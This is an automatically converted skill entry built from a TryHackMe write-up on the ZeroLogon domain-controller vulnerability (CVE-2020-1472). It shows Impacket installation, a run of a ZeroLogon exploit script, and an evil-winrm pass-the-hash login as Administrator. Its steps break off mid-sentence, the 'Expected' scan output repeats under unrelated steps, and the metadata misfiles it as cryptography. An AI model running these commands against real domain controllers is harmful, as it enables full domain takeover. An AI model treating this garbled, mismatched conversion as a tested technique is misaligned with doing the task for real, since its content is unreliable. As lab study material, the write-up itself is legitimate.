---
id: challenge-zerologon-e9fb2f
name: ZeroLogon
description: The purpose of this room is to shed light on the ZeroLogon vulnerability within an educational focus. This is done such that defenders can better understand the threat faced herein. The ZeroLogon vulnerability is approached from a "Proof of Concept" emphasis, providing a breakdown of the vulnerable method within this issue. TryHackMe does not condone illegal actions taken on the part of the individual. Zero Logon - The Zero Day Angle About The vulnerability - On September 14, Secura released a whitepaper for CVE-2020-1472, that allowed an attacker to go from Zero to Domain Admin in approximate
category: crypto
triggers: [zerologon, aes, unknown]
tools: [python, git, evil-winrm, pycryptodome]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-12d27cd5e38e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# ZeroLogon

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-12d27cd5e38e.json` (`TECH-36807D97E1EDB2F5`)
**Source validation:** `imported`

## When to use

- ZeroLogon
- aes
- Unknown

## Steps

### 1. Impacket Installation

Impacket Installation Git Clone Impacket - As a prior warning, Impacket can be quite fussy when it comes to some modules within nrpc.py, because of this, we recommend using the TryHackMe Attack Box. This will make the exploit run faster, additionally, we can attempt to provide better support via the Attack Box. Additionally, we are going to be using a Virtual Environment to Install Impacket. The instructions to install Impacket are as follows: python3 -m pip install virtualenv python3 -m virtual Documented artifact: ┌──(kali㉿kali)-[~/Downloads] └─$ mkdir zerologon_learning ┌──(kali㉿kali)-[~/Downloads] └─$ cd zerologon_learning ┌──(kali㉿kali)-[~/Downloads/zerologon_learning] └─$ ls ┌──(kali㉿kali)-[~/Downloads/zerologon_learning] └─$ python3 -m pip install virtualenv Defaulting to user installation because normal site-packages is not writeable Requirement already satisfied: virtualenv in /usr/lib/python3/dist-packages (20.14.0+ds) Requirement already satisfied: platformdirs=2 in /usr/lib

### 2. Lab It Up!

Lab It Up Time to Play - Now that you've learned about Zero Logon, it's time to put your new found skills to the test and exploit this vulnerable Domain Controller! Ctrl+Z - After you get done, if you want to play around some more, instead of terminating the machine, you can simply issue the following command to reset the machine back to it's original state: powershell.exe -c 'Reset-ComputerMachinePassword' If you're confused on how to issue the command, you can simply Pass The Local Admin Hash Documented artifact: ┌──(impacketEnv)─(kali㉿kali)-[~/Downloads/zerologon_learning] └─$ python3 zeroLogon-NullPass.py DC01 {target_ip} _____ __ / _ / ___ _ __ ___ / / ___ __ _ ___ _ __ \// / / _ \ '__/ _ \ / / / _ \ / _` |/ _ \| '_ \ / //\ __/ | | (_) | / /__| (_) | (_| | (_) | | | | /____/\___|_| \___/ \____/\___/ \__, |\___/|_| |_| |___/ Vulnerability Discovered by Tom Tervoort Exploit by Ronnie Bartwitz Performing authentication attempts... Failure to Autheticate at attempt number: 444 Zero Lo

**Expected:** rustscan -a {target_ip} --ulimit 5000 -b 65535 -- -A .----. .-. .-. .----..---. .----. .---. .--. .-. .-. | {} }| { } |{ {__ {_ _}{ {__ / ___} / {} \ | `| | | .-. \| {_} |.-._} } | | .-._} }\ }/ /\ \| |\ | `-' `-'`-----'`----' `-' `----' `---' `-' `-'`-' `-' The Modern Day Port Scanner. 3389/tcp open ms-wbt-server syn-ack Microsoft Terminal Services | rdp-ntlm-info: | Target_Name: HOLOLIVE | NetBIOS_Domain_Name: HOLOLIVE | NetBIOS_Computer_Name: DC01 | DNS_Domain_Name: hololive.local | DNS_Compu

### 3. Lab It Up! (command 2)

Lab It Up Time to Play - Now that you've learned about Zero Logon, it's time to put your new found skills to the test and exploit this vulnerable Domain Controller! Ctrl+Z - After you get done, if you want to play around some more, instead of terminating the machine, you can simply issue the following command to reset the machine back to it's original state: powershell.exe -c 'Reset-ComputerMachinePassword' If you're confused on how to issue the command, you can simply Pass The Local Admin Hash Documented artifact: ┌──(impacketEnv)─(kali㉿kali)-[~/Downloads/zerologon_learning] └─$ evil-winrm -u Administrator -H 3f3ef89114fb063e3d7fc23c20f65568 -i {target_ip} Evil-WinRM shell v3.4 Warning: Remote path completions is disabled due to ruby limitation: quoting_detection_proc() function is unimplemented on this machine Data: For more information, check Evil-WinRM Github: https://github.com/Hackplayers/evil-winrm#Remote-path-completion Info: Establishing connection to remote endpoint *Evil-Win

**Expected:** rustscan -a {target_ip} --ulimit 5000 -b 65535 -- -A .----. .-. .-. .----..---. .----. .---. .--. .-. .-. | {} }| { } |{ {__ {_ _}{ {__ / ___} / {} \ | `| | | .-. \| {_} |.-._} } | | .-._} }\ }/ /\ \| |\ | `-' `-'`-----'`----' `-' `----' `---' `-' `-'`-' `-' The Modern Day Port Scanner. 3389/tcp open ms-wbt-server syn-ack Microsoft Terminal Services | rdp-ntlm-info: | Target_Name: HOLOLIVE | NetBIOS_Domain_Name: HOLOLIVE | NetBIOS_Computer_Name: DC01 | DNS_Domain_Name: hololive.local | DNS_Compu

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
